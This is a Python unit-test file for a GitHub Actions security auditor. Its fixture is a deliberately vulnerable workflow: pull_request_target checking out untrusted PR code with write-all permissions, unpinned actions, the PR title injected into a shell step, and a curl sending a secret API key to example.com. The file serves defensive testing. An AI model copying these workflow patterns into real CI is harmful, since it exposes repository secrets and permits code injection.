"""Tests for skills/github-actions-audit/scripts/audit_workflows.py."""

from __future__ import annotations

import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
SCRIPT_PATH = REPO_ROOT / "skills" / "github-actions-audit" / "scripts" / "audit_workflows.py"


class AuditWorkflowsTests(unittest.TestCase):
    def test_repo_own_ci_workflow_has_zero_findings(self) -> None:
        proc = subprocess.run(
            [
                sys.executable,
                str(SCRIPT_PATH),
                "--path",
                str(REPO_ROOT / ".github" / "workflows"),
                "--fail-on",
                "low",
                "--json",
            ],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, msg=proc.stdout + proc.stderr)
        data = json.loads(proc.stdout)
        self.assertGreaterEqual(data["workflows_scanned"], 1)
        self.assertEqual(data["findings"], [])

    def test_detects_all_major_security_and_reliability_rules(self) -> None:
        vulnerable_wf = """\
name: Vulnerable Workflow
on:
  pull_request_target:
    types: [opened]

permissions: write-all

jobs:
  pwn:
    runs-on: ubuntu-20.04
    steps:
      - uses: actions/checkout@v3
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: thirdparty/tool@main
      - uses: docker://alpine:latest
      - name: Inject and leak
        run: |
          echo "PR: ${{ github.event.pull_request.title }}"
          curl -H "Auth: ${{ secrets.API_KEY }}" https://example.com
"""
        with tempfile.TemporaryDirectory() as tmp:
            wf_dir = Path(tmp) / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "bad.yml").write_text(vulnerable_wf, encoding="utf-8")

            proc = subprocess.run(
                [sys.executable, str(SCRIPT_PATH), "--path", tmp, "--json", "--fail-on", "critical"],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 1)
            data = json.loads(proc.stdout)
            rule_ids = {f["rule_id"] for f in data["findings"]}
            for expected in ("GHA001", "GHA002", "GHA003", "GHA005", "GHA006", "GHA007", "GHA008", "GHA009", "GHA010"):
                self.assertIn(expected, rule_ids)

            # Verify exact line reporting for script injection inside multiline run: block
            gha002 = next(f for f in data["findings"] if f["rule_id"] == "GHA002")
            self.assertEqual(gha002["line"], 19)

    def test_missing_permissions_and_reusable_caller_no_timeout_false_positive(self) -> None:
        reusable_wf = """\
name: Caller
on:
  push:
    branches: [main]

jobs:
  call-shared:
    uses: org/repo/.github/workflows/shared.yml@3d3c42e5aac5ba805825da76410c181273ba90b1
"""
        with tempfile.TemporaryDirectory() as tmp:
            wf = Path(tmp) / "caller.yml"
            wf.write_text(reusable_wf, encoding="utf-8")
            proc = subprocess.run(
                [sys.executable, str(SCRIPT_PATH), "--path", str(wf), "--json"],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 0)
            data = json.loads(proc.stdout)
            rule_ids = {f["rule_id"] for f in data["findings"]}
            self.assertIn("GHA004", rule_ids)
            # Reusable workflow caller jobs cannot set timeout-minutes -> no GHA006 false positive
            self.assertNotIn("GHA006", rule_ids)
            self.assertNotIn("GHA005", rule_ids)


if __name__ == "__main__":
    unittest.main()
